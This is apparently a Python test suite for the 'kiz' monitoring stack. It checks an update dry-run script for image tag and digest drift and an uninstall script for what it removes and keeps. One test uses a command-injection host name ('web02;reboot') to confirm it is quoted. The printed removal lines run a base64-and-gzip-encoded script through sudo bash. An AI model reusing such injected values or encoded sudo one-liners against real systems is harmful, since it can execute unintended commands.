    tag = u.path.rsplit("/", 1)[1]   # 0.76.1 was pushed again since kiz pinned it; 0.76.2 is as pinned
    print(json.dumps({"name": tag, "digest": "sha256:" + {"0.76.1": "2", "0.76.2": "1"}.get(tag, "3") * 64}))
elif u.netloc == "hub.docker.com" and "/tags/" in u.path and not u.path.endswith("/tags"):
    # the digest a pinned tag points to now: the pinned one ("1"), except MOVED (that repository's tag pushed again)
    repo = u.path.split("/repositories/")[1].split("/tags/")[0]
    print(json.dumps({"name": u.path.rsplit("/", 1)[1], "digest": "sha256:" + ("2" if repo == os.environ.get("MOVED") else "1") * 64}))
elif u.netloc == "hub.docker.com":
    repo = url.split("/repositories/")[1].split("/tags")[0]
    tags = {"wazuh/wazuh-manager": ["4.14.9", "4.15.0", "5.0.0-rc2"], "zabbix/zabbix-server-pgsql": ["ubuntu-8.0.0", "ubuntu-8.0.2"],
            "library/postgres": ["18.6", "18.7"], "aquasec/trivy": ["canary", "latest", "0.76.2", "0.76.1"],
            "library/caddy": ["2.11.9-alpine", "2.12.0-alpine", "2.13.0-builder-alpine", "2.13.0"],
            "cloudflare/cloudflared": ["2026.11.0", "2026.11.0-arm64", "2007-b0297f0"],
            "victoriametrics/victoria-metrics": ["heads-blockcache-0-gffe7cc3ebe", "latest", "v1.158.0-enterprise-fips",
                                                 "v1.158.0-scratch", "v1.158.0", "v1.157.0", "v1.148.11-enterprise"],
            "prom/alertmanager": ["main-distroless", "main", "v0", "latest", "v0.36.0-distroless", "v0.36.0", "v0.35.1"],
            "otel/opentelemetry-collector": ["nightly", "0.168.0-nightly.6b458ff", "0.168.0-nightly.6b458ff-arm64",
                                             "0.167.0", "0.166.0"],
            "smallstep/step-ca": ["hsm", "0.30.3-hsm", "0.30.3", "0.30.2"],
            "smallstep/step-cli": ["trixie", "0.31.1-trixie", "0.31.1", "0.31.0"]}.get(repo)
    if repo == "library/python":
        tags = [f"3.15.0a{i}-bookworm-{j}" for i in range(9) for j in range(20)] + ["3.14.11-slim-trixie", "3.14.10-slim-trixie"]
    if tags is None:
        sys.exit(22)
    if q.get("name"):
        tags = [t for t in tags if q["name"][0] in t]
    print(json.dumps({"results": [{"name": t} for t in tags[:int(q.get("page_size", ["10"])[0])]]}))
elif u.netloc == "ghcr.io" and u.path == "/token":
    print(json.dumps({"token": "anonymous"}))
elif u.netloc == "ghcr.io" and u.path == "/v2/betterleaks/betterleaks/tags/list":
    print("HTTP/2 200\\r\\ncontent-type: application/json\\r\\n\\r")   # -i: the headers first
    print(json.dumps({"name": "betterleaks/betterleaks", "tags": ["v1.9.0", "v1.10.1", "v2.0.0-rc.8", "latest"]}))
elif u.netloc == "gcr.io" and u.path == "/v2/distroless/cc-debian13/manifests/latest":
    print("HTTP/2 200\\r\\ndocker-content-digest: sha256:" + "b" * 64 + "\\r\\n\\r")
elif u.netloc == "packages.wazuh.com" and u.path.endswith("/wazuh-certs-tool.sh"):
    sys.stdout.write("# the certificate tool, changed\\n\\n")   # two last newlines: the hash is of the bytes as sent
elif u.netloc == "pypi.org":
    rel = {"zizmor": {"1.31.1": [{}], "1.32.0": [{}], "1.33.0": [{"yanked": True}], "1.34.0a1": [{}]},
           "bandit": {"1.9.4": [{}]}, "git-filter-repo": {"2.47.0": [{}], "2.48.0": [{}]}}[u.path.split("/")[2]]
    print(json.dumps({"releases": rel}))
else:
    sys.exit(22)
""")
        (self.root / "bin" / "curl").chmod(0o755)

    def run_it(self, *args, env=None):
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", **(env or {})}
        return subprocess.run([str(self.root / "scripts" / "update-dry-run.sh"), *args], capture_output=True, text=True,
                              env=env, cwd=self.tmp.name, timeout=60)

    def test_every_part_of_kiz_server_is_checked(self):
        r = self.run_it()
        self.assertEqual(r.returncode, 10, r.stderr)
        for line in ("WAZUH_VERSION: 4.14.9 -> 4.15.0", "ZABBIX_VERSION: 8.0.0 -> 8.0.2", "POSTGRES_IMAGE: 18.6 -> 18.7",
                     "PYTHON_IMAGE: 3.14.10 -> 3.14.11",          # a repository with many tags is still checked
                     "TRIVY_IMAGE: 0.76.1 -> 0.76.2", "CADDY_IMAGE: 2.11.9 -> 2.12.0",
                     "CLOUDFLARED_IMAGE: 2026.10.7 -> 2026.11.0", "BETTERLEAKS_VERSION: 1.9.0 -> 1.10.1",
                     # the new monitoring: VictoriaMetrics' version is its two images' and the rules' tester's
                     "VICTORIAMETRICS_VERSION: v1.157.0 -> v1.158.0", "ALERTMANAGER_IMAGE: v0.35.1 -> v0.36.0",
                     "OTELCOL_IMAGE: 0.166.0 -> 0.167.0",
                     "STEP_CA_IMAGE: 0.30.2 -> 0.30.3", "STEP_CLI_IMAGE: 0.31.0 -> 0.31.1",
                     "DISTROLESS_IMAGE: sha256:aaaaaaaaaaaa -> sha256:bbbbbbbbbbbb"):
            self.assertIn(line, r.stdout)
        self.assertNotIn("rc", r.stdout)                 # no release candidates
        self.assertNotIn("ZIZMOR", r.stdout + r.stderr)  # the developers' tools: ./dev outdated
        self.assertEqual(r.stderr, "")

    def test_a_new_wazuh_certificate_tool_is_named_with_its_hash(self):
        # Wazuh replaces the file in place, and ./kiz install refuses any other: said before a new install stops
        import hashlib
        now = hashlib.sha256(b"# the certificate tool, changed\n\n").hexdigest()
        r = self.run_it()
        self.assertIn(f"WAZUH_CERTS_TOOL_SHA256: {'c' * 12}", r.stdout)
        self.assertIn(now[:12], r.stdout)
        self.assertNotIn("WAZUH_CERTS_TOOL_SHA256", r.stderr)
        (self.root / "versions.env").write_text(self.VERSIONS.replace("c" * 64, now))
        r = self.run_it()
        self.assertNotIn("WAZUH_CERTS_TOOL_SHA256", r.stdout + r.stderr)
        curl = self.root / "bin" / "curl"   # packages.wazuh.com out of reach: not checked, not "changed"
        curl.write_text(curl.read_text().replace('u.netloc == "packages.wazuh.com"', 'u.netloc == "nowhere"'))
        r = self.run_it()
        self.assertIn("WAZUH_CERTS_TOOL_SHA256", r.stderr)
        self.assertNotIn("WAZUH_CERTS_TOOL_SHA256", r.stdout)

    def test_a_generator_image_moved_to_another_digest_is_named(self):
        r = self.run_it()
        self.assertIn(f"WAZUH_CERTS_GENERATOR_IMAGE: sha256:{'e' * 12} -> sha256:{'f' * 12}", r.stdout)
        self.assertNotIn("WAZUH_CERTS_GENERATOR_IMAGE", r.stderr)
        # the index's digest is the one a pull by tag gets: pinned, the generator is not named at all
        (self.root / "versions.env").write_text(self.VERSIONS.replace("e" * 64, "f" * 64))
        r = self.run_it()
        self.assertEqual(r.returncode, 10, r.stderr)
        self.assertIn("POSTGRES_IMAGE: 18.6 -> 18.7", r.stdout)
        self.assertNotIn("WAZUH_CERTS_GENERATOR_IMAGE", r.stdout + r.stderr)
        # one architecture's digest pinned: another image than the tag's
        (self.root / "versions.env").write_text(self.VERSIONS.replace("e" * 64, "a" * 64))
        r = self.run_it()
        self.assertIn(f"WAZUH_CERTS_GENERATOR_IMAGE: sha256:{'a' * 12} -> sha256:{'f' * 12}", r.stdout)

    def test_a_generator_tag_docker_hub_does_not_answer_for_is_named_and_the_rest_still_checked(self):
        for case, env in {"unreachable": {"GEN_HUB": "", "GEN_HUB_RC": "22"}, "empty": {"GEN_HUB": ""}, "not json": {"GEN_HUB": "<html>"},
                          "no digest": {"GEN_HUB": "{}"}, "null": {"GEN_HUB": '{"digest": null}'},
                          "only the architectures'": {"GEN_HUB": '{"images": [{"digest": "sha256:' + "a" * 64 + '"}]}'},
                          "short": {"GEN_HUB": '{"digest": "sha256:fff"}'},
                          "not hex": {"GEN_HUB": '{"digest": "sha256:' + "g" * 64 + '"}'},
                          "another algorithm": {"GEN_HUB": '{"digest": "sha512:' + "f" * 128 + '"}'},
                          "an answer, then a failure": {"GEN_HUB_RC": "22"} | {"GEN_HUB": '{"digest": "sha256:' + "f" * 64 + '"}'}}.items():
            with self.subTest(case):
                r = self.run_it(env=env)
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertEqual(r.stderr.count("WAZUH_CERTS_GENERATOR_IMAGE"), 1, r.stderr)
                self.assertIn("Could not check:", r.stderr)
                self.assertNotIn("WAZUH_CERTS_GENERATOR_IMAGE", r.stdout)
                self.assertIn("POSTGRES_IMAGE: 18.6 -> 18.7", r.stdout)   # one bad lookup hides nothing else
                self.assertIn(f"WAZUH_CERTS_TOOL_SHA256: {'c' * 12}", r.stdout)   # checked after the generator

    def test_a_missing_or_doubled_generator_pin_is_named_and_the_rest_still_checked(self):
        lines = [l for l in self.VERSIONS.splitlines(True) if not l.startswith("WAZUH_CERTS_GENERATOR_IMAGE=")]
        pin = f"wazuh/wazuh-certs-generator:0.0.4@sha256:{'f' * 64}"   # the digest Docker Hub names: no news alone
        for case, text, env in (("missing", "".join(lines), {}),
                                # ./kiz install reads the file, not the caller's environment: neither does this
                                ("missing, though exported", "".join(lines), {"WAZUH_CERTS_GENERATOR_IMAGE": pin}),
                                ("twice", "".join(lines) + f"WAZUH_CERTS_GENERATOR_IMAGE={pin}\nWAZUH_CERTS_GENERATOR_IMAGE=\n", {})):
            with self.subTest(case):
                (self.root / "versions.env").write_text(text)
                r = self.run_it(env=env)
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertIn("Could not check:", r.stderr)
                self.assertEqual(r.stderr.count("WAZUH_CERTS_GENERATOR_IMAGE"), 1, r.stderr)
                self.assertIn("POSTGRES_IMAGE: 18.6 -> 18.7", r.stdout)
                self.assertIn(f"WAZUH_CERTS_TOOL_SHA256: {'c' * 12}", r.stdout)

    def test_a_trivy_tag_that_points_to_another_image_now_is_named_apart_from_a_new_version(self):
        r = self.run_it()
        self.assertIn("TRIVY_IMAGE: 0.76.1 -> 0.76.2", r.stdout)
        moved = next(l for l in r.stdout.splitlines() if "now points to another image" in l)
        self.assertIn(f"sha256:{'1' * 12}", moved)
        self.assertIn(f"sha256:{'2' * 12}", moved)
        self.assertIn("keep the pinned digest", moved)        # the tampered 0.69.4-0.69.6 came this way
        self.assertNotIn("pick a digest", moved)
        self.assertNotIn("TRIVY_IMAGE", r.stderr)
        curl = self.root / "bin" / "curl"   # Docker Hub out of reach: named once, not twice
        curl.write_text(curl.read_text().replace('u.netloc == "hub.docker.com"', 'u.netloc == "nowhere"'))
        r = self.run_it()
        self.assertEqual(r.stderr.count("TRIVY_IMAGE"), 1, r.stderr)

    def test_each_part_s_tag_that_points_to_another_image_now_is_named(self):
        # a tag pushed again (or tampered with): kiz server keeps the pinned image, and the dry-run says so
        for repo, key in (("library/postgres", "POSTGRES_IMAGE"), ("zabbix/zabbix-agent2", "ZABBIX_AGENT_IMAGE"),
                          ("wazuh/wazuh-indexer", "WAZUH_INDEXER_IMAGE"), ("cloudflare/cloudflared", "CLOUDFLARED_IMAGE")):
            with self.subTest(key):
                r = self.run_it(env={"MOVED": repo})
                moved = [l for l in r.stdout.splitlines() if "now points to another image" in l]
                self.assertEqual(sorted(l.split(":")[0].strip() for l in moved), sorted(["TRIVY_IMAGE", key]))
                line = next(l for l in moved if l.strip().startswith(key))
                self.assertIn("keep the pinned digest", line)
                self.assertNotIn(key, r.stderr)

    def test_the_build_image_pinned_by_digest_names_a_newer_python_and_a_moved_tag(self):
        curl = self.root / "bin" / "curl"   # which URLs were asked, to see the pinned tag itself was looked up
        curl.write_text(curl.read_text().replace("url = sys.argv[-1]\n",
            "url = sys.argv[-1]\nopen(os.path.join(os.path.dirname(__file__), 'urls'), 'a').write(url + '\\n')\n", 1))
        r = self.run_it(env={"MOVED": "library/python"})
        self.assertIn("PYTHON_IMAGE: 3.14.10 -> 3.14.11", r.stdout)
        self.assertIn("PYTHON_IMAGE: tag 3.14.10-slim-trixie now points to another image", r.stdout)
        self.assertNotIn("PYTHON_IMAGE", r.stderr)          # looked up, not named as a lookup that failed
        urls = (self.root / "bin" / "urls").read_text().splitlines()
        self.assertIn("https://hub.docker.com/v2/repositories/library/python/tags/3.14.10-slim-trixie", urls)

    def test_the_build_image_still_on_its_pinned_digest_is_not_named_as_moved(self):
        r = self.run_it()
        self.assertNotIn("PYTHON_IMAGE: tag", r.stdout)

    def test_a_moved_tag_is_not_a_newer_release(self):
        # official images are built again under the same tag: that is said apart, under its own heading
        r = self.run_it(env={"MOVED": "library/caddy"})
        out = r.stdout.splitlines()
        head = next(i for i, l in enumerate(out) if "now point to another image" in l and not l.startswith("  "))
        moved = [i for i, l in enumerate(out) if l.startswith("  ") and "now points to another image" in l]
        newer = [i for i, l in enumerate(out) if l.startswith("  ") and " -> " in l and "now points" not in l]
        self.assertTrue(moved and newer)
        self.assertLess(max(newer), head)
        self.assertLess(head, min(moved))

    def test_the_daily_notice_names_a_moved_tag_of_trivy_only(self):
        # official images are built again under one tag: a daily notice for each would be noise nobody acts on
        (self.root / "kiz").write_text('#!/usr/bin/env bash\nprintf "%s\\n" "$@" > "$(dirname "$0")/sent"\n')
        (self.root / "kiz").chmod(0o755)
        r = self.run_it("--notify", env={"MOVED": "library/caddy"})
        self.assertEqual(r.returncode, 10, r.stderr)
        sent = (self.root / "sent").read_text()
        self.assertIn("POSTGRES_IMAGE: 18.6 -> 18.7", sent)
        self.assertIn("TRIVY_IMAGE: tag 0.76.1 now points to another image", sent)    # how a tampered one came
        self.assertNotIn("CADDY_IMAGE: tag", sent)
        self.assertIn("CADDY_IMAGE: tag 2.11.9-alpine now points to another image", r.stdout)   # still shown

    def test_a_new_version_names_the_image_keys_to_change_with_it(self):
        # ./kiz starts nothing when a Zabbix or Wazuh image's tag is not the version: they change together
        r = self.run_it()
        wazuh = next(l for l in r.stdout.splitlines() if l.strip().startswith("WAZUH_VERSION:"))
        for key in ("WAZUH_MANAGER_IMAGE", "WAZUH_INDEXER_IMAGE", "WAZUH_DASHBOARD_IMAGE"):
            self.assertIn(key, wazuh)
        zabbix = next(l for l in r.stdout.splitlines() if l.strip().startswith("ZABBIX_VERSION:"))
        self.assertIn("ZABBIX_AGENT_IMAGE", zabbix)
        postgres = next(l for l in r.stdout.splitlines() if l.strip().startswith("POSTGRES_IMAGE:"))
        self.assertIn("digest", postgres)

    def test_a_missing_image_key_is_named_and_the_rest_still_checked(self):
        (self.root / "versions.env").write_text("\n".join(l for l in self.VERSIONS.splitlines()
                                                          if not l.startswith("CADDY_IMAGE=")) + "\n")
        r = self.run_it()
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("CADDY_IMAGE", r.stderr)
        self.assertIn("CLOUDFLARED_IMAGE: 2026.10.7 -> 2026.11.0", r.stdout)

    def test_a_part_s_pinned_tag_that_cannot_be_looked_up_is_named(self):
        curl = self.root / "bin" / "curl"
        curl.write_text(curl.read_text().replace('elif u.netloc == "hub.docker.com" and "/tags/" in u.path',
                                                 'elif u.netloc == "nowhere" and "/tags/" in u.path'))
        r = self.run_it()
        for key in ("POSTGRES_IMAGE", "ZABBIX_SERVER_IMAGE", "WAZUH_DASHBOARD_IMAGE", "CADDY_IMAGE", "PYTHON_IMAGE"):
            self.assertIn(key, r.stderr)
        self.assertEqual(r.returncode, 1)

    def test_the_developers_tools_with_dev(self):
        r = self.run_it("--dev")
        self.assertEqual(r.returncode, 10, r.stderr)
        self.assertIn("ZIZMOR_VERSION: 1.31.1 -> 1.32.0", r.stdout)   # not the yanked one, not the alpha
        self.assertNotIn("BANDIT", r.stdout + r.stderr)                # already the newest
        self.assertIn("GIT_FILTER_REPO_VERSION: 2.47.0 -> 2.48.0", r.stdout)

    def test_up_to_date_says_so(self):
        (self.root / "versions.env").write_text(
            self.VERSIONS.replace("4.14.9", "4.15.0").replace("8.0.0", "8.0.2")
            .replace("18.6", "18.7").replace("3.14.10", "3.14.11").replace("0.76.1", "0.76.2").replace("2.11.9", "2.12.0")
            .replace("2026.10.7", "2026.11.0").replace("1.9.0", "1.10.1").replace(self.PINNED, "sha256:" + "b" * 64)
            .replace("v1.157.0", "v1.158.0").replace("v0.35.1", "v0.36.0").replace("0.166.0", "0.167.0")
            .replace("0.30.2", "0.30.3").replace("0.31.0", "0.31.1")
            .replace("c" * 64, __import__("hashlib").sha256(b"# the certificate tool, changed\n\n").hexdigest())
            .replace("e" * 64, "f" * 64))
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("none", r.stdout)

    def test_one_unreachable_part_does_not_hide_the_others(self):
        curl = self.root / "bin" / "curl"
        curl.write_text(curl.read_text().replace('"library/postgres": ["18.6", "18.7"]', '"library/nope": []')
                        .replace('u.path == "/token"', 'u.path == "/no-token"'))
        r = self.run_it()
        self.assertIn("WAZUH_VERSION: 4.14.9 -> 4.15.0", r.stdout)       # still reported
        self.assertIn("POSTGRES_IMAGE", r.stderr)                        # and the ones not checked are named
        self.assertIn("BETTERLEAKS_VERSION", r.stderr)
        self.assertEqual(r.returncode, 1)

    def test_behind_a_proxy_ghcr_is_still_checked(self):
        # with https_proxy, curl -i prints the proxy's answer to CONNECT before ghcr.io's headers (CodeRabbit, #12)
        curl = self.root / "bin" / "curl"
        curl.write_text(curl.read_text().replace(
            '    print("HTTP/2 200\\r\\ncontent-type: application/json\\r\\n\\r")',
            '    if "--suppress-connect-headers" not in sys.argv:\n'
            '        print("HTTP/1.1 200 Connection established\\r\\n\\r")\n'
            '    print("HTTP/2 200\\r\\ncontent-type: application/json\\r\\n\\r")'))
        r = self.run_it(env={"https_proxy": "http://proxy.example:3128"})
        self.assertIn("BETTERLEAKS_VERSION: 1.9.0 -> 1.10.1", r.stdout)
        self.assertNotIn("BETTERLEAKS_VERSION", r.stderr)
        self.assertEqual(r.returncode, 10, r.stderr)

    def test_a_newer_betterleaks_names_its_image_to_pin_with_it(self):
        r = self.run_it()
        [line] = [l for l in r.stdout.splitlines() if "BETTERLEAKS_VERSION: 1.9.0 -> 1.10.1" in l]
        self.assertIn("BETTERLEAKS_IMAGE: the new tag and its digest", line)
        self.assertEqual(r.returncode, 10, r.stderr)   # BETTERLEAKS_IMAGE itself is not named as not checked

    def test_a_betterleaks_image_the_scans_refuse_is_named_as_not_checked(self):
        for case, value in {"a tag": "ghcr.io/betterleaks/betterleaks:v1.9.0",
                            "another version": "ghcr.io/betterleaks/betterleaks:v1.8.0@sha256:" + "b" * 64}.items():
            with self.subTest(case):
                (self.root / "versions.env").write_text(re.sub(r"(?m)^BETTERLEAKS_IMAGE=.*$", "BETTERLEAKS_IMAGE=" + value,
                                                               self.VERSIONS))
                r = self.run_it()
                self.assertIn("BETTERLEAKS_IMAGE", r.stderr)
                self.assertEqual(r.returncode, 1)

    def test_more_tags_than_one_page_is_not_checked(self):
        # the registry lists tags in name order: the newest may be on a page not read
        curl = self.root / "bin" / "curl"
        curl.write_text(curl.read_text().replace("content-type: application/json", 'link: </v2/x/tags/list?last=v1.9>; rel=\\"next\\"'))
        r = self.run_it()
        self.assertIn("BETTERLEAKS_VERSION", r.stderr)
        self.assertNotIn("BETTERLEAKS_VERSION", r.stdout)
        self.assertEqual(r.returncode, 1)

    def test_an_entry_nothing_checks_is_named(self):
        (self.root / "versions.env").write_text(self.VERSIONS + "NEWTOOL_VERSION=1.0.0\n")
        r = self.run_it()
        self.assertIn("NEWTOOL_VERSION", r.stderr)
        self.assertEqual(r.returncode, 1)

    def test_unknown_option(self):
        self.assertEqual(self.run_it("--nope").returncode, 2)


class UninstallTest(unittest.TestCase):
    """scripts/uninstall.sh: removes kiz's containers, data, images and files; keeps .env and config/kiz.toml."""

    DOCKER = """#!/usr/bin/env bash
echo "$*" >> "$(dirname "$0")/../docker.log"
case "$*" in
  "ps -aq --filter label=com.docker.compose.project=kiz") printf 'c1\\nc2\\n' ;;
  "ps -a --filter label=com.docker.compose.project=kiz --format {{.Image}}") printf 'zabbix/zabbix-web:x\\nkiz/kiz-core:local\\n' ;;
  "volume ls -q --filter label=com.docker.compose.project=kiz") printf 'kiz_zabbix-db\\nkiz_kiz-state\\n' ;;
  "network ls -q --filter label=com.docker.compose.project=kiz") printf 'n1\\n' ;;
  "volume inspect kiz_trivy-cache") exit 0 ;;
esac
"""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        for f in ("uninstall.sh", "agent-remove.sh"):
            if (REPO / "scripts" / f).exists():
                shutil.copy(REPO / "scripts" / f, self.root / "scripts" / f)
        copy_ui_lib(self.root)
        (self.root / "versions.env").write_text("TRIVY_IMAGE=aquasec/trivy:0.70.0@sha256:" + "8" * 64 + "\nBETTERLEAKS_VERSION=1.9.0\n" + "BETTERLEAKS_IMAGE=ghcr.io/betterleaks/betterleaks:v1.9.0@sha256:" + "b" * 64 + "\n" +
                                               "POSTGRES_IMAGE=postgres:18.6@sha256:" + "5" * 64 + "\n"
                                               "WAZUH_INDEXER_IMAGE=wazuh/wazuh-indexer:4.14.9@sha256:" + "6" * 64 + "\n"
                                               "ZABBIX_AGENT_IMAGE=zabbix/zabbix-agent2:ubuntu-8.0.0@sha256:" + "4" * 64 + "\n"
                                               # a part added later: removed without a list to keep in step
                                               "NEWPART_IMAGE=example/newpart:1.0@sha256:" + "3" * 64 + "\n"
                                               "PYTHON_IMAGE=python:3.14.10-slim-trixie@sha256:" + "2" * 64 + "\n"
                                               f"DISTROLESS_IMAGE=gcr.io/distroless/cc-debian13@sha256:{'0' * 64}\n"
                                               f"WAZUH_CERTS_GENERATOR_IMAGE=wazuh/wazuh-certs-generator:0.0.4@sha256:{'9' * 64}\n")
        (self.root / ".env").write_text("SECRET=1\n")
        (self.root / "config").mkdir()
        (self.root / "config" / "kiz.toml").write_text("x")
        (self.root / "compose").mkdir()
        (self.root / "compose" / "notify.generated.yml").write_text("x")
        (self.root / "vendor" / "wazuh-docker").mkdir(parents=True)
        (self.root / "bin").mkdir()
        (self.root / "bin" / "docker").write_text(self.DOCKER)
        (self.root / "bin" / "docker").chmod(0o755)
        self.agent = Path(self.tmp.name) / "ossec"

    def run_it(self, *args, stdin="", env=None):
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_WAZUH_AGENT_DIR": str(self.agent),
               "XDG_CACHE_HOME": str(Path(self.tmp.name) / "no-cache"), "KIZ_SYSCTL_CONF": str(Path(self.tmp.name) / "none"),
               **(env or {})}
        return subprocess.run([str(self.root / "scripts" / "uninstall.sh"), *args], input=stdin, capture_output=True,
                              text=True, env=env, cwd=tempfile.gettempdir(), timeout=60)

    def docker(self):
        f = self.root / "docker.log"
        return f.read_text() if f.exists() else ""

    def test_asks_first_and_removes_nothing_without_a_yes(self):
        r = self.run_it()   # no terminal to type "uninstall" in
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("--yes", r.stderr)
        self.assertNotIn(" rm", self.docker())
        self.assertTrue((self.root / "vendor").exists())
        for what in ("kiz_zabbix-db", "kiz_trivy-cache", "vendor"):   # the list of what would go is shown first
            self.assertIn(what, r.stdout + r.stderr)

    def test_removes_kiz_only_and_keeps_secrets_and_settings(self):
        r = self.run_it("--yes")
        self.assertEqual(r.returncode, 0, r.stderr)
        log = self.docker()
        self.assertIn("rm -f c1 c2", log)
        self.assertIn("volume rm kiz_zabbix-db kiz_kiz-state kiz_trivy-cache", log)
        self.assertIn("network rm n1", log)
        for image in ("zabbix/zabbix-web:x", "kiz/kiz-core:local", "aquasec/trivy:0.70.0",
                      "aquasec/trivy@sha256:" + "8" * 64,     # as kiz pulls it now: by digest
                      "postgres@sha256:" + "5" * 64, "postgres:18.6",   # by digest, and by its tag before
                      "wazuh/wazuh-indexer@sha256:" + "6" * 64, "wazuh/wazuh-indexer:4.14.9",
                      "zabbix/zabbix-agent2@sha256:" + "4" * 64, "zabbix/zabbix-agent2:ubuntu-8.0.0",
                      "example/newpart@sha256:" + "3" * 64, "example/newpart:1.0",
                      "ghcr.io/gitleaks/gitleaks:v8.30.1",     # left by kiz before the move to Betterleaks
                      "ghcr.io/betterleaks/betterleaks:v1.9.0", "wazuh/wazuh-certs-generator:0.0.4",
                      "ghcr.io/betterleaks/betterleaks@sha256:" + "b" * 64,   # by digest, and by its tag before
                      "python@sha256:" + "2" * 64, "python:3.14.10-slim-trixie",   # by digest, and by its tag before
                      f"gcr.io/distroless/cc-debian13@sha256:{'0' * 64}",
                      # the certificate generator as ./kiz install pulls it now: by digest, with no tag of its own
                      f"wazuh/wazuh-certs-generator@sha256:{'9' * 64}"):
            self.assertIn(image, log.split())   # each as a whole: a tag is not removed by its digest's name
        # the root-owned certificates go in a container; the kiz-core image has no shell or rm, only python
        self.assertRegex(log, r"run --rm --user 0 --entrypoint python -v \S+/vendor:/v kiz/kiz-core:local -I -c .*shutil\.rmtree\(\"/v/wazuh-docker\"")
        self.assertNotIn("prune", log)          # never other people's Docker things
        self.assertFalse((self.root / "vendor").exists())
        for gone in ("compose/notify.generated.yml",):
            self.assertFalse((self.root / gone).exists(), gone)
        self.assertTrue((self.root / ".env").exists())
        self.assertTrue((self.root / "config" / "kiz.toml").exists())
        out = r.stdout + r.stderr
        self.assertIn(f"rm -rf {self.root}/.env {self.root}/config/kiz.toml", out)   # how to remove them too
        self.assertIn(f"rm -rf {self.root}", out)                               # and the folder

    def test_what_is_kept_stands_out(self):
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_WAZUH_AGENT_DIR": str(self.agent),
               "CLICOLOR_FORCE": "1"}
        out = subprocess.run([str(self.root / "scripts" / "uninstall.sh"), "--yes"], capture_output=True, text=True,
                             env=env, cwd=tempfile.gettempdir(), timeout=60).stdout
        kept = [l for l in out.splitlines() if "kept" in l.lower()]
        self.assertTrue(kept)
        for line in kept:
            self.assertIn("\033[1;33m", line)     # yellow: do not miss this

    def test_shows_how_to_remove_the_wazuh_agent_when_it_is_installed(self):
        self.agent.mkdir()
        out = self.run_it("--yes").stdout
        self.assertEqual(self.remove_lines(out).get("kiz-server"), AGENT_REMOVE)   # the same line as a target's
        self.assertNotIn("sudo", self.docker())   # kiz never runs it

    KIZ = """#!/usr/bin/env bash
case "$*" in
  "exec -T wazuh.manager /var/ossec/bin/agent_control -l")
    printf '%s\\n' 'Wazuh agent_control. List of available agents:' '   ID: 000, Name: kiz01 (server), IP: 127.0.0.1, Active/Local' \\
      '   ID: 001, Name: kiz-server, IP: any, Active' '   ID: 002, Name: app01, IP: any, Active' '   ID: 003, Name: db01, IP: any, Disconnected' ;;
  "core zabbix-hosts") printf 'zabbix\\tkiz-server\\tavailable\\nzabbix\\tapp01\\tavailable\\nzabbix\\tweb02\\tunknown\\nzabbix-hosts: complete\\n' ;;
  *) exit 1 ;;
esac
"""

    def fake_kiz(self, body=None):
        (self.root / "kiz").write_text(body or self.KIZ)
        (self.root / "kiz").chmod(0o755)

    @staticmethod
    def remove_lines(out):
        """{agent name: the script inside} for each removal line printed."""
        import base64, gzip
        found = {}
        for m in re.finditer(r'sudo env KIZ_AGENT_NAME=(\S+) bash -c "\$\(echo ([A-Za-z0-9+/=]+) \| base64 -d \| gunzip\)"', out):
            found[m[1]] = gzip.decompress(base64.b64decode(m[2])).decode()
        return found

    def test_names_every_server_whose_agents_still_send_here_with_the_line_that_removes_them(self):
        self.fake_kiz()
        r = self.run_it("--yes")
        self.assertEqual(r.returncode, 0, r.stderr)
        out = r.stdout + r.stderr
        lines = self.remove_lines(out)
        # Wazuh's and Zabbix's lists together, once each; kiz server itself and Wazuh's manager are not targets
        self.assertEqual(set(lines), {"app01", "db01", "web02"})
        self.assertNotIn("kiz01", out)                                 # Wazuh's manager (ID 000) is no server of yours
        self.assertEqual(set(lines.values()), {AGENT_REMOVE})
        for name in ("app01", "db01", "web02"):
            self.assertIn(f"On {name} (log in with: ssh {name})", out)
        self.assertIn("they keep this kiz server's key", out)        # why it matters
        self.assertIn("./kiz scan app01", out)                         # and how to add them to the new kiz server
        self.assertLess(out.index("app01"), out.index("kiz was removed"))   # shown before anything goes, too

    def test_a_list_kiz_server_cannot_give_is_said_with_what_to_do(self):
        self.fake_kiz("#!/usr/bin/env bash\nexit 1\n")   # the containers are not running
        r = self.run_it("--yes")
        self.assertEqual(r.returncode, 0, r.stderr)
        out = r.stdout + r.stderr
        self.assertIn("could not list the servers whose agents send to this kiz server", out)
        self.assertIn("./kiz start", out)
        self.assertEqual(set(self.remove_lines(out)), {"<server>"})    # the line, with what to fill in
        self.assertIn("<server>: the ssh name of each server", out)

    def test_a_name_with_shell_characters_gets_a_quoted_line(self):
        self.fake_kiz(self.KIZ.replace("web02", "web02;reboot"))
        r = self.run_it("--yes")
        out = r.stdout + r.stderr
        lines = self.remove_lines(out)
        self.assertIn("web02\\;reboot", lines)                          # one word to the shell, not two commands
        self.assertNotIn("KIZ_AGENT_NAME=web02;", out)
        self.assertIn("ssh web02\\;reboot", out)

    def test_every_other_thing_kiz_leaves_is_named_with_the_command_that_removes_it(self):
        (self.root / ".env.Ab12Cd").write_text("SECRET=1\n")            # a temporary copy env_set left
        (self.root / ".kiz-server").write_text("kiz01\n")
        cache = Path(self.tmp.name) / "cache"
        (cache / "kiz").mkdir(parents=True)
        sysctl = Path(self.tmp.name) / "99-kiz.conf"
        sysctl.write_text("vm.max_map_count=262144\n")
        env = {"XDG_CACHE_HOME": str(cache), "KIZ_SYSCTL_CONF": str(sysctl)}
        r = self.run_it("--yes", env=env)
        self.assertEqual(r.returncode, 0, r.stderr)
        out = r.stdout + r.stderr
        rm = next(l for l in out.splitlines() if l.strip().startswith("rm ") and ".env" in l)
        for f in (".env", ".env.Ab12Cd", "config/kiz.toml", ".kiz-server"):
            self.assertIn(f"{self.root}/{f}", rm)
        self.assertIn(f"{cache}/kiz", rm)
        self.assertIn(f"sudo rm -f {sysctl}", out)
        self.assertIn("the agents' key", out)                           # what .env still holds
